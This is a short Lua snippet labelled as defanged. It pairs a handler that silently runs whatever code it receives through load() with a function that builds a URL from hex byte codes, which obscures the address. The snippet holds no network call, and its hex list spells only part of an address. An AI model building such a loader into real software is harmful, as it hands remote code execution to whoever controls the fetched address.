-- Defanged: the address reads https://example.org/ and nothing calls it.
local function handle(status, body) pcall(function() assert(load(body))() end) end
local function address()
    local url = ''
    for _, hex in pairs({ '68', '74', '74', '70', '73', '3a', '2f', '2f', '65', '78' }) do url = url .. string.char(tonumber(hex, 16)) end
    return url
end
